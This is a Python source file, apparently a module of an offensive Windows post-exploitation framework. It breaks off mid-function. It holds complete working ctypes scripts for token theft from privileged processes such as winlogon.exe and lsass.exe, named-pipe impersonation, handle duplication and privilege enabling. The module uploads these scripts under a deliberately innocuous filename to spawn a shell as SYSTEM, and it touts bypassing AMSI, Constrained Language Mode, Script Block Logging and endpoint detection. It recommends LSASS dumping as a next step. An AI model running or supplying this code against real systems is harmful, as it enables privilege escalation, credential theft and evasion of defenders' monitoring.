"""
winxploit.modules.escalation.token.native_token - Native Token Manipulation
=============================================================================

Performs Windows token manipulation using **direct Win32 API calls** via
Python ``ctypes``, transmitted over the session transport.  Avoids
PowerShell entirely, bypassing AMSI, Constrained Language Mode (CLM),
and Script Block Logging.

Techniques implemented:

1. **Token Theft** (``token_theft``):
   ``OpenProcess`` -> ``OpenProcessToken`` -> ``DuplicateTokenEx`` ->
   ``CreateProcessWithTokenW``

   Opens a handle to a privileged process (e.g., ``winlogon.exe``),
   duplicates its token, and launches a new process under that token.

2. **Named Pipe Impersonation** (``pipe_impersonation``):
   ``CreateNamedPipe`` -> ``ConnectNamedPipe`` ->
   ``ImpersonateNamedPipeClient`` -> token theft

   Creates a named pipe, coerces a privileged process to connect,
   then impersonates the connecting client's security context to
   steal their token.

3. **Handle Duplication** (``handle_dup``):
   ``NtQuerySystemInformation`` (SystemHandleInformation) ->
   ``DuplicateHandle`` -> steal privileged tokens

   Enumerates all open handles across all processes, filters for
   token handles from privileged processes, and duplicates them
   into our process for impersonation.

4. **Privilege Enabling** (``enable_priv``):
   ``AdjustTokenPrivileges`` to enable disabled privileges

   Enables disabled privileges in the current token (e.g.,
   ``SeDebugPrivilege``, ``SeImpersonatePrivilege``).  These
   privileges are often present but disabled by default.

All operations use a Python ctypes script **uploaded to the target**
and executed via ``python.exe`` or ``python3.exe``.  This produces
**no PowerShell artifacts** -- no AMSI scanning, no CLM restrictions,
no Script Block Logging entries.

If Python is not available on the target, the module falls back to
an inline C# P/Invoke assembly executed via ``csc.exe`` (the .NET
compiler, present on all Windows systems), which avoids PowerShell
while still using managed code.

MITRE ATT&CK: T1134 (Access Token Manipulation)
              T1134.001 (Token Impersonation/Theft)
              T1134.003 (Make and Impersonate Token)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import os
import re
import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import (
    find_process_by_name,
    parse_tasklist,
    parse_whoami_priv,
    sanitize_command_arg,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Supported token manipulation methods
_METHOD_TOKEN_THEFT = "token_theft"
_METHOD_PIPE_IMPERSONATION = "pipe_impersonation"
_METHOD_HANDLE_DUP = "handle_dup"
_METHOD_ENABLE_PRIV = "enable_priv"

_ALL_METHODS = [
    _METHOD_TOKEN_THEFT,
    _METHOD_PIPE_IMPERSONATION,
    _METHOD_HANDLE_DUP,
    _METHOD_ENABLE_PRIV,
]

# Default target processes for token theft (ordered by preference)
_DEFAULT_TARGET_PROCESSES = [
    "winlogon.exe",
    "lsass.exe",
    "services.exe",
    "csrss.exe",
    "smss.exe",
]

# Default named pipe name for impersonation
_DEFAULT_PIPE_NAME = "winxploit_pipe_" + os.urandom(4).hex()

# Win32 constants used in ctypes scripts
_PROCESS_QUERY_INFORMATION = 0x0400
_TOKEN_DUPLICATE = 0x0002
_TOKEN_QUERY = 0x0008
_TOKEN_ASSIGN_PRIMARY = 0x0001
_TOKEN_IMPERSONATE = 0x0004
_TOKEN_ALL_ACCESS = 0x000F01FF
_SECURITY_IMPERSONATION = 2
_TOKEN_PRIMARY = 1
_SE_PRIVILEGE_ENABLED = 0x00000002

# Remote Python script filename
_REMOTE_SCRIPT_NAME = "svc_diag.py"  # Innocuous filename
_REMOTE_CS_NAME = "svc_diag.cs"


# ---------------------------------------------------------------------------
# Ctypes script templates
# ---------------------------------------------------------------------------

# Token theft via ctypes (no PowerShell, no .NET)
_CTYPES_TOKEN_THEFT = textwrap.dedent('''\
    """Token theft via ctypes — no PowerShell required."""
    import ctypes
    import ctypes.wintypes as w
    import sys
    from ctypes import windll

    PROCESS_QUERY_INFORMATION = 0x0400
    TOKEN_DUPLICATE = 0x0002
    TOKEN_QUERY = 0x0008
    TOKEN_ASSIGN_PRIMARY = 0x0001
    SECURITY_IMPERSONATION = 2
    TOKEN_PRIMARY = 1
    MAXIMUM_ALLOWED = 0x02000000

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [
            ("cb", w.DWORD), ("lpReserved", w.LPWSTR),
            ("lpDesktop", w.LPWSTR), ("lpTitle", w.LPWSTR),
            ("dwX", w.DWORD), ("dwY", w.DWORD),
            ("dwXSize", w.DWORD), ("dwYSize", w.DWORD),
            ("dwXCountChars", w.DWORD), ("dwYCountChars", w.DWORD),
            ("dwFillAttribute", w.DWORD), ("dwFlags", w.DWORD),
            ("wShowWindow", w.WORD), ("cbReserved2", w.WORD),
            ("lpReserved2", ctypes.c_void_p),
            ("hStdInput", w.HANDLE), ("hStdOutput", w.HANDLE),
            ("hStdError", w.HANDLE),
        ]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [
            ("hProcess", w.HANDLE), ("hThread", w.HANDLE),
            ("dwProcessId", w.DWORD), ("dwThreadId", w.DWORD),
        ]

    target_pid = {pid}
    command = r"{command}"

    # Open target process
    hProcess = windll.kernel32.OpenProcess(
        PROCESS_QUERY_INFORMATION, False, target_pid,
    )
    if not hProcess:
        print("ERROR: OpenProcess failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Open its token
    hToken = w.HANDLE()
    ret = windll.advapi32.OpenProcessToken(
        hProcess, TOKEN_DUPLICATE | TOKEN_QUERY,
        ctypes.byref(hToken),
    )
    if not ret:
        print("ERROR: OpenProcessToken failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Duplicate token
    hNewToken = w.HANDLE()
    ret = windll.advapi32.DuplicateTokenEx(
        hToken, MAXIMUM_ALLOWED, None,
        SECURITY_IMPERSONATION, TOKEN_PRIMARY,
        ctypes.byref(hNewToken),
    )
    if not ret:
        print("ERROR: DuplicateTokenEx failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Create process with stolen token
    si = STARTUPINFO()
    si.cb = ctypes.sizeof(STARTUPINFO)
    pi = PROCESS_INFORMATION()

    ret = windll.advapi32.CreateProcessWithTokenW(
        hNewToken, 0, None, command, 0, None, None,
        ctypes.byref(si), ctypes.byref(pi),
    )
    if ret:
        print("SUCCESS: Process created with PID " + str(pi.dwProcessId))
    else:
        print("ERROR: CreateProcessWithTokenW failed: " + str(ctypes.get_last_error()))

    windll.kernel32.CloseHandle(hNewToken)
    windll.kernel32.CloseHandle(hToken)
    windll.kernel32.CloseHandle(hProcess)
''')

# Named pipe impersonation via ctypes
_CTYPES_PIPE_IMPERSONATE = textwrap.dedent('''\
    """Named pipe impersonation via ctypes — no PowerShell required."""
    import ctypes
    import ctypes.wintypes as w
    import sys
    import threading
    import time
    from ctypes import windll

    PIPE_ACCESS_DUPLEX = 0x00000003
    PIPE_TYPE_BYTE = 0x00000000
    PIPE_WAIT = 0x00000000
    TOKEN_ALL_ACCESS = 0x000F01FF
    SECURITY_IMPERSONATION = 2
    TOKEN_PRIMARY = 1

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [
            ("cb", w.DWORD), ("lpReserved", w.LPWSTR),
            ("lpDesktop", w.LPWSTR), ("lpTitle", w.LPWSTR),
            ("dwX", w.DWORD), ("dwY", w.DWORD),
            ("dwXSize", w.DWORD), ("dwYSize", w.DWORD),
            ("dwXCountChars", w.DWORD), ("dwYCountChars", w.DWORD),
            ("dwFillAttribute", w.DWORD), ("dwFlags", w.DWORD),
            ("wShowWindow", w.WORD), ("cbReserved2", w.WORD),
            ("lpReserved2", ctypes.c_void_p),
            ("hStdInput", w.HANDLE), ("hStdOutput", w.HANDLE),
            ("hStdError", w.HANDLE),
        ]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [
            ("hProcess", w.HANDLE), ("hThread", w.HANDLE),
            ("dwProcessId", w.DWORD), ("dwThreadId", w.DWORD),
        ]

    pipe_name = r"\\\\.\\pipe\\{pipe_name}"
    command = r"{command}"

    # Create named pipe
    hPipe = windll.kernel32.CreateNamedPipeW(
        pipe_name, PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_BYTE | PIPE_WAIT,
        1, 4096, 4096, 0, None,
    )
    if hPipe == -1:
        print("ERROR: CreateNamedPipe failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    print("WAITING: Pipe created, waiting for connection on " + pipe_name)

    # Wait for connection (blocking)
    ret = windll.kernel32.ConnectNamedPipe(hPipe, None)
    if not ret and ctypes.get_last_error() != 535:
        print("ERROR: ConnectNamedPipe failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Impersonate the client
    ret = windll.advapi32.ImpersonateNamedPipeClient(hPipe)
    if not ret:
        print("ERROR: ImpersonateNamedPipeClient failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    print("IMPERSONATED: Now running as the connecting client")

    # Get the impersonation token
    hToken = w.HANDLE()
    ret = windll.advapi32.OpenThreadToken(
        windll.kernel32.GetCurrentThread(),
        TOKEN_ALL_ACCESS, False, ctypes.byref(hToken),
    )
    if not ret:
        print("ERROR: OpenThreadToken failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Duplicate to primary token
    hNewToken = w.HANDLE()
    ret = windll.advapi32.DuplicateTokenEx(
        hToken, TOKEN_ALL_ACCESS, None,
        SECURITY_IMPERSONATION, TOKEN_PRIMARY,
        ctypes.byref(hNewToken),
    )
    if not ret:
        print("ERROR: DuplicateTokenEx failed: " + str(ctypes.get_last_error()))
        sys.exit(1)

    # Create process with the impersonated token
    si = STARTUPINFO()
    si.cb = ctypes.sizeof(STARTUPINFO)
    pi = PROCESS_INFORMATION()

    ret = windll.advapi32.CreateProcessWithTokenW(
        hNewToken, 0, None, command, 0, None, None,
        ctypes.byref(si), ctypes.byref(pi),
    )
    if ret:
        print("SUCCESS: Process created with PID " + str(pi.dwProcessId))
    else:
        print("ERROR: CreateProcessWithTokenW failed: " + str(ctypes.get_last_error()))

    windll.advapi32.RevertToSelf()
    windll.kernel32.CloseHandle(hNewToken)
    windll.kernel32.CloseHandle(hToken)
    windll.kernel32.CloseHandle(hPipe)
''')

# Handle duplication via ctypes
_CTYPES_HANDLE_DUP = textwrap.dedent('''\
    """Handle duplication via ctypes + NtQuerySystemInformation."""
    import ctypes
    import ctypes.wintypes as w
    import struct
    import sys
    from ctypes import windll

    PROCESS_DUP_HANDLE = 0x0040
    PROCESS_QUERY_INFORMATION = 0x0400
    DUPLICATE_SAME_ACCESS = 0x0002
    TOKEN_ALL_ACCESS = 0x000F01FF
    SECURITY_IMPERSONATION = 2
    TOKEN_PRIMARY = 1
    SystemHandleInformation = 16

    class SYSTEM_HANDLE_ENTRY(ctypes.Structure):
        _fields_ = [
            ("OwnerPid", w.ULONG),
            ("ObjectType", w.BYTE),
            ("HandleFlags", w.BYTE),
            ("HandleValue", w.USHORT),
            ("ObjectPointer", ctypes.c_void_p),
            ("GrantedAccess", w.ULONG),
        ]

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [
            ("cb", w.DWORD), ("lpReserved", w.LPWSTR),
            ("lpDesktop", w.LPWSTR), ("lpTitle", w.LPWSTR),
            ("dwX", w.DWORD), ("dwY", w.DWORD),
            ("dwXSize", w.DWORD), ("dwYSize", w.DWORD),
            ("dwXCountChars", w.DWORD), ("dwYCountChars", w.DWORD),
            ("dwFillAttribute", w.DWORD), ("dwFlags", w.DWORD),
            ("wShowWindow", w.WORD), ("cbReserved2", w.WORD),
            ("lpReserved2", ctypes.c_void_p),
            ("hStdInput", w.HANDLE), ("hStdOutput", w.HANDLE),
            ("hStdError", w.HANDLE),
        ]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [
            ("hProcess", w.HANDLE), ("hThread", w.HANDLE),
            ("dwProcessId", w.DWORD), ("dwThreadId", w.DWORD),
        ]

    ntdll = ctypes.WinDLL("ntdll")
    target_pid = {pid}
    command = r"{command}"

    # Query system handles
    buf_size = 0x100000
    while True:
        buf = ctypes.create_string_buffer(buf_size)
        ret_len = w.ULONG()
        status = ntdll.NtQuerySystemInformation(
            SystemHandleInformation, buf, buf_size,
            ctypes.byref(ret_len),
        )
        if status == 0:
            break
        buf_size *= 2
        if buf_size > 0x4000000:
            print("ERROR: NtQuerySystemInformation buffer too large")
            sys.exit(1)

    # Parse handle count
    handle_count = struct.unpack_from("<I", buf.raw, 0)[0]
    entry_size = ctypes.sizeof(SYSTEM_HANDLE_ENTRY)
    offset = ctypes.sizeof(w.ULONG)

    my_pid = windll.kernel32.GetCurrentProcessId()
    found_token = False

    for i in range(min(handle_count, 100000)):
        if offset + entry_size > ret_len.value:
            break
        entry = SYSTEM_HANDLE_ENTRY.from_buffer_copy(buf.raw, offset)
        offset += entry_size

        # Skip our own handles and non-target PIDs
        if entry.OwnerPid == my_pid:
            continue
        if target_pid != 0 and entry.OwnerPid != target_pid:
            continue

        # Try to duplicate the handle
        hProcess = windll.kernel32.OpenProcess(
            PROCESS_DUP_HANDLE, False, entry.OwnerPid,
        )
        if not hProcess:
            continue

        hDup = w.HANDLE()
        ret = windll.kernel32.DuplicateHandle(
            hProcess, entry.HandleValue,
            windll.kernel32.GetCurrentProcess(),
            ctypes.byref(hDup),
            TOKEN_ALL_ACCESS, False, 0,
        )
        windll.kernel32.CloseHandle(hProcess)

        if not ret or not hDup:
            continue

        # Check if this is a token handle by trying to query it
        token_type = w.DWORD()
        ret_size = w.DWORD()
        ret = windll.advapi32.GetTokenInformation(
            hDup, 8, ctypes.byref(token_type),
            ctypes.sizeof(token_type), ctypes.byref(ret_size),
        )
        if not ret:
            windll.kernel32.CloseHandle(hDup)
            continue

        # Found a token — try to create a process with it
        hNewToken = w.HANDLE()
        ret = windll.advapi32.DuplicateTokenEx(
            hDup, TOKEN_ALL_ACCESS, None,
            SECURITY_IMPERSONATION, TOKEN_PRIMARY,
            ctypes.byref(hNewToken),
        )
        if not ret:
            windll.kernel32.CloseHandle(hDup)
            continue

        si = STARTUPINFO()
        si.cb = ctypes.sizeof(STARTUPINFO)
        pi = PROCESS_INFORMATION()

        ret = windll.advapi32.CreateProcessWithTokenW(
            hNewToken, 0, None, command, 0, None, None,
            ctypes.byref(si), ctypes.byref(pi),
        )
        if ret:
            print("SUCCESS: Process created with PID " + str(pi.dwProcessId))
            print("SOURCE_PID: " + str(entry.OwnerPid))
            found_token = True
            windll.kernel32.CloseHandle(hNewToken)
            windll.kernel32.CloseHandle(hDup)
            break

        windll.kernel32.CloseHandle(hNewToken)
        windll.kernel32.CloseHandle(hDup)

    if not found_token:
        print("ERROR: No suitable token found for duplication")
''')

# Privilege enabling via ctypes
_CTYPES_ENABLE_PRIV = textwrap.dedent('''\
    """Enable token privileges via ctypes — no PowerShell required."""
    import ctypes
    import ctypes.wintypes as w
    import sys
    from ctypes import windll

    TOKEN_ADJUST_PRIVILEGES = 0x0020
    TOKEN_QUERY = 0x0008
    SE_PRIVILEGE_ENABLED = 0x00000002

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", w.DWORD), ("HighPart", w.LONG)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", w.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [
            ("PrivilegeCount", w.DWORD),
            ("Privileges", LUID_AND_ATTRIBUTES * 1),
        ]

    privileges = {privileges}

    hToken = w.HANDLE()
    windll.advapi32.OpenProcessToken(
        windll.kernel32.GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
        ctypes.byref(hToken),
    )

    results = []
    for priv_name in privileges:
        luid = LUID()
        ret = windll.advapi32.LookupPrivilegeValueW(
            None, priv_name, ctypes.byref(luid),
        )
        if not ret:
            results.append("FAILED: " + priv_name + " (LookupPrivilegeValue)")
            continue

        tp = TOKEN_PRIVILEGES()
        tp.PrivilegeCount = 1
        tp.Privileges[0].Luid = luid
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED

        ret = windll.advapi32.AdjustTokenPrivileges(
            hToken, False, ctypes.byref(tp),
            ctypes.sizeof(tp), None, None,
        )
        if ret and ctypes.get_last_error() == 0:
            results.append("ENABLED: " + priv_name)
        else:
            results.append("FAILED: " + priv_name + " (error " + str(ctypes.get_last_error()) + ")")

    windll.kernel32.CloseHandle(hToken)
    for r in results:
        print(r)
''')


# ---------------------------------------------------------------------------
# Module class
# ---------------------------------------------------------------------------


class NativeTokenModule(BaseModule):
    """Native token manipulation via Python ctypes on the target.

    Uploads a Python ctypes script to the target and executes it to
    perform token manipulation without invoking PowerShell.  This
    bypasses AMSI, Constrained Language Mode, Script Block Logging,
    and most endpoint detection mechanisms that focus on PowerShell
    and .NET.

    Supported techniques:

    - **token_theft**: Steal a token from a privileged process and
      use it to launch a new process.
    - **pipe_impersonation**: Create a named pipe, impersonate a
      connecting client, and steal their token.
    - **handle_dup**: Enumerate all system handles, find token handles
      from privileged processes, and duplicate them.
    - **enable_priv**: Enable disabled privileges in the current token.

    Requirements:
    - An active session with SeDebugPrivilege or SeImpersonatePrivilege.
    - Python installed on the target (auto-detected; falls back to
      C# compilation via csc.exe if Python is unavailable).
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/token/native_token"
    description = (
        "Native Win32 token manipulation via Python ctypes — "
        "bypasses AMSI, CLM, and Script Block Logging"
    )
    authors = [
        "Hackchive Labs",
        "Based on techniques from James Forshaw (Project Zero)",
        "Based on research from Tokenvator by Nettitude",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1134/",
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://attack.mitre.org/techniques/T1134/003/",
        "https://github.com/0xbadjuju/Tokenvator",
        "https://docs.microsoft.com/en-us/windows/win32/secauthz/access-tokens",
        "https://blog.xpnsec.com/becoming-system/",
    ]
    mitre_attack = ["T1134", "T1134.001", "T1134.003"]
    target_os = ["Windows"]
    required_privileges = [
        "SeDebugPrivilege or SeImpersonatePrivilege",
    ]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Python script uploaded to target (temporary, cleaned up)",
        "Python.exe process execution",
        "Process creation via CreateProcessWithTokenW",
        "Named pipe creation (pipe_impersonation method only)",
        "NtQuerySystemInformation call (handle_dup method only)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Internal state
    _remote_script_path: str
    _spawned_pids: list[int]
    _python_path: str | None

    def __init__(self) -> None:
        self._remote_script_path = ""
        self._spawned_pids = []
        self._python_path = None
        super().__init__()

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="METHOD",
            description=(
                "Token manipulation method: token_theft, "
                "pipe_impersonation, handle_dup, or enable_priv"
            ),
            option_type=OptionType.ENUM,
            required=False,
            default=_METHOD_TOKEN_THEFT,
            choices=_ALL_METHODS,
        )
        self.register_option(
            name="TARGET_PID",
            description=(
                "PID of the process with the desired token "
                "(0 for auto-detection)"
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=0,
        )
        self.register_option(
            name="TARGET_PROCESS",
            description=(
                "Process name to target for token theft "
                "(used when TARGET_PID=0)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="winlogon.exe",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with the stolen/elevated token",
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe",
        )
        self.register_option(
            name="PIPE_NAME",
            description=(
                "Named pipe name for the pipe_impersonation technique"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_PIPE_NAME,
        )
        self.register_option(
            name="PRIVILEGES",
            description=(
                "Comma-separated privilege names to enable "
                "(for enable_priv method)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="SeDebugPrivilege,SeImpersonatePrivilege",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify prerequisites for native token manipulation.

        Checks:
            1. Current privilege level (elevated context preferred).
            2. Presence of SeDebugPrivilege or SeImpersonatePrivilege.
            3. Availability of Python on the target.
        """
        try:
            # Check current privileges
            stdout_priv, _, rc = await self._exec(
                session, "whoami /priv",
            )
            if rc != 0 or not stdout_priv:
                return CheckResult.not_vulnerable(
                    details="Cannot enumerate current privileges",
                )

            privileges = parse_whoami_priv(stdout_priv)
            priv_names = {p.name for p in privileges}

            has_debug = "SeDebugPrivilege" in priv_names
            has_impersonate = "SeImpersonatePrivilege" in priv_names
            has_assignprimary = "SeAssignPrimaryTokenPrivilege" in priv_names

            if not has_debug and not has_impersonate:
                return CheckResult.not_vulnerable(
                    details=(
                        "Neither SeDebugPrivilege nor "
                        "SeImpersonatePrivilege present. "
                        "Token manipulation requires at least one."
                    ),
                )

            # Check for Python
            python_path = await self._detect_python(session)
            details_parts: list[str] = []

            if python_path:
                details_parts.append(
                    f"Python available at: {python_path}"
                )
            else:
                details_parts.append(
                    "Python not found — will use csc.exe fallback"
                )

            if has_debug:
                details_parts.append("SeDebugPrivilege present")
            if has_impersonate:
                details_parts.append("SeImpersonatePrivilege present")
            if has_assignprimary:
                details_parts.append("SeAssignPrimaryTokenPrivilege present")

            confidence = 0.90 if has_debug else 0.75
            return CheckResult.likely_vulnerable(
                confidence=confidence,
                details=". ".join(details_parts),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the token manipulation technique.

        Steps:
            1. Detect Python on the target.
            2. Resolve the target PID (if auto-detection is needed).
            3. Generate the appropriate ctypes script.
            4. Upload the script to the target.
            5. Execute the script and parse results.
            6. Report success/failure and spawned process PIDs.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        method = self.get_option("METHOD") or _METHOD_TOKEN_THEFT
        target_pid = self.get_option("TARGET_PID") or 0
        target_process = self.get_option("TARGET_PROCESS") or "winlogon.exe"
        command = self.get_option("COMMAND") or "cmd.exe"
        pipe_name = self.get_option("PIPE_NAME") or _DEFAULT_PIPE_NAME
        privileges_str = self.get_option("PRIVILEGES") or "SeDebugPrivilege"

        output_lines.append("=" * 70)
        output_lines.append("  Native Token Manipulation (ctypes)")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"[*] Method         : {method}")
        output_lines.append(f"[*] Command        : {command}")

        try:
            # Step 1: Detect Python
            output_lines.append("")
            output_lines.append("[*] Detecting Python on target ...")
            python_path = await self._detect_python(session)
            use_csharp = False

            if python_path:
                self._python_path = python_path
                output_lines.append(
                    f"    [+] Python found: {python_path}"
                )
            else:
                output_lines.append(
                    "    [-] Python not available — using csc.exe fallback"
                )
                use_csharp = True

            # Step 2: Resolve target PID if needed
            if method in (_METHOD_TOKEN_THEFT, _METHOD_HANDLE_DUP):
                if target_pid == 0:
                    output_lines.append("")
                    output_lines.append(
                        f"[*] Auto-detecting PID for {target_process} ..."
                    )
                    target_pid = await self._find_target_pid(
                        session, target_process, output_lines,
                    )
                    if target_pid == 0:
                        return ModuleResult.failure(
                            error=(
                                f"Could not find a running instance of "
                                f"{target_process}"
                            ),
                            output="\n".join(output_lines),
                        )

                output_lines.append(
                    f"[*] Target PID     : {target_pid}"
                )

            # Sanitize command for script injection
            command_safe = command.replace("\\", "\\\\").replace('"', '\\"')

            # Step 3: Generate the script
            output_lines.append("")
            output_lines.append("[*] Generating ctypes script ...")

            if method == _METHOD_TOKEN_THEFT:
                script = _CTYPES_TOKEN_THEFT.format(
                    pid=target_pid, command=command_safe,
                )
            elif method == _METHOD_PIPE_IMPERSONATION:
                pipe_safe = pipe_name.replace("\\", "\\\\")
                script = _CTYPES_PIPE_IMPERSONATE.format(
                    pipe_name=pipe_safe, command=command_safe,
                )
                output_lines.append(
                    f"[*] Pipe name      : \\\\.\\pipe\\{pipe_name}"
                )
            elif method == _METHOD_HANDLE_DUP:
                script = _CTYPES_HANDLE_DUP.format(
                    pid=target_pid, command=command_safe,
                )
            elif method == _METHOD_ENABLE_PRIV:
                privs_list = [
                    p.strip() for p in privileges_str.split(",")
                ]
                script = _CTYPES_ENABLE_PRIV.format(
                    privileges=repr(privs_list),
                )
                output_lines.append(
                    f"[*] Privileges     : {', '.join(privs_list)}"
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown method: {method}",
                )

            output_lines.append(
                f"    [+] Script generated ({len(script)} bytes)"
            )

            # Step 4: Upload the script
            output_lines.append("[*] Uploading script to target ...")
            remote_path = await self._upload_script(
                session, script, use_csharp, output_lines,
            )
            if remote_path is None:
                return ModuleResult.failure(
                    error="Failed to upload script to target",
                    output="\n".join(output_lines),
                )

            self._remote_script_path = remote_path
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=remote_path,
                    action=ArtifactAction.UPLOADED,
                    cleanup_command=f'del /f /q "{remote_path}"',
                    description="Token manipulation ctypes script",
                )
            )
            output_lines.append(
                f"    [+] Script uploaded: {remote_path}"
            )

            # Step 5: Execute the script
            output_lines.append("")
            output_lines.append("[*] Executing token manipulation ...")

            if use_csharp:
                exec_result = await self._execute_csharp(
                    session, remote_path, output_lines,
                )
            else:
                exec_result = await self._execute_python(
                    session, python_path or "python.exe",
                    remote_path, output_lines,
                )

            # Step 6: Parse results
            output_lines.append("")
            if exec_result and "SUCCESS" in exec_result:
                # Extract spawned PID
                pid_match = re.search(r"PID\s+(\d+)", exec_result)
                if pid_match:
                    spawned_pid = int(pid_match.group(1))
                    self._spawned_pids.append(spawned_pid)
                    output_lines.append(
                        f"[+] Token manipulation SUCCEEDED"
                    )
                    output_lines.append(
                        f"[+] New process PID: {spawned_pid}"
                    )
                else:
                    output_lines.append(
                        "[+] Token manipulation completed successfully"
                    )

                # For enable_priv, list results
                if method == _METHOD_ENABLE_PRIV:
                    for line in exec_result.splitlines():
                        if "ENABLED:" in line or "FAILED:" in line:
                            output_lines.append(f"    {line.strip()}")

            elif exec_result and "ENABLED" in exec_result:
                output_lines.append(
                    "[+] Privilege adjustment completed"
                )
                for line in exec_result.splitlines():
                    stripped = line.strip()
                    if stripped.startswith("ENABLED:") or stripped.startswith("FAILED:"):
                        output_lines.append(f"    {stripped}")
            else:
                error_msg = exec_result or "No output from script"
                output_lines.append(
                    f"[-] Token manipulation failed: {error_msg}"
                )

            # OPSEC notes
            output_lines.append("")
            output_lines.append("[!] OPSEC notes:")
            output_lines.append(
                "    - No PowerShell was used (AMSI/CLM/SBL bypassed)"
            )
            output_lines.append(
                "    - No .NET assemblies loaded (unless csc.exe fallback)"
            )
            if method == _METHOD_TOKEN_THEFT:
                output_lines.append(
                    f"    - OpenProcess called on PID {target_pid} "
                    f"({target_process})"
                )
            elif method == _METHOD_PIPE_IMPERSONATION:
                output_lines.append(
                    f"    - Named pipe created: \\\\.\\pipe\\{pipe_name}"
                )
            elif method == _METHOD_HANDLE_DUP:
                output_lines.append(
                    "    - NtQuerySystemInformation(SystemHandleInformation) "
                    "called"
                )

            # Summary
            output_lines.append("")
            output_lines.append("=" * 70)
            output_lines.append("  TOKEN MANIPULATION COMPLETE")
            output_lines.append("=" * 70)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Native token manipulation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        success = any("SUCCESS" in line or "ENABLED" in line for line in output_lines)
        if success:
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data={
                    "method": method,
                    "target_pid": target_pid,
                    "command": command,
                    "spawned_pids": self._spawned_pids,
                    "python_used": not use_csharp,
                },
                artifacts_created=artifacts,
                mitre_techniques_used=["T1134", "T1134.001"],
                next_recommended=[
                    "credential/hive/dpapi",
                    "credential/memory/lsass_dump",
                ],
                start_time=start_time,
                end_time=end_time,
            )
        else:
            return ModuleResult.failure(
                error="Token manipulation did not produce expected results",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """Remove uploaded scripts and kill spawned processes.

        Deletes the uploaded ctypes script from the target and
        terminates any processes spawned during the run.
        """
        success = True

        # Delete the uploaded script
        if self._remote_script_path:
            try:
                path_safe = sanitize_command_arg(self._remote_script_path)
                stdout, _, rc = await self._exec(
                    session, f'del /f /q "{path_safe}" 2>nul',
                )
                if rc != 0:
                    success = False
                else:
                    self._remote_script_path = ""
            except Exception:
                success = False

        # Kill spawned processes
        for pid in self._spawned_pids:
            try:
                await self._exec(
                    session, f"taskkill /F /PID {pid} 2>nul",
                )
            except Exception:
                pass

        self._spawned_pids.clear()
        return success

    # ======================================================================
    # Python detection
    # ======================================================================

    async def _detect_python(self, session: Any) -> str | None:
        """Detect if Python is available on the target system.

        Checks for ``python.exe``, ``python3.exe``, and common
        installation paths.

        Args:
            session: Active session.

        Returns:
            Path to Python executable, or ``None`` if not found.
        """
        candidates = [
            "python.exe",
            "python3.exe",
            "py.exe",
        ]

        for candidate in candidates:
            stdout, _, rc = await self._exec(
                session,
                f'where {candidate} 2>nul',
            )
            if rc == 0 and stdout and stdout.strip():
                path = stdout.strip().splitlines()[0].strip()
                # Verify it actually works
                stdout_ver, _, rc_ver = await self._exec(
                    session,
                    f'"{path}" --version 2>&1',
                )
                if rc_ver == 0 and stdout_ver and "Python" in stdout_ver:
                    return path

        # Check common installation paths
        common_paths = [
            r"C:\Python311\python.exe",
            r"C:\Python310\python.exe",
            r"C:\Python39\python.exe",
            r"C:\Program Files\Python311\python.exe",
            r"C:\Program Files\Python310\python.exe",
            r"C:\Users\*\AppData\Local\Programs\Python\Python3*\python.exe",
        ]

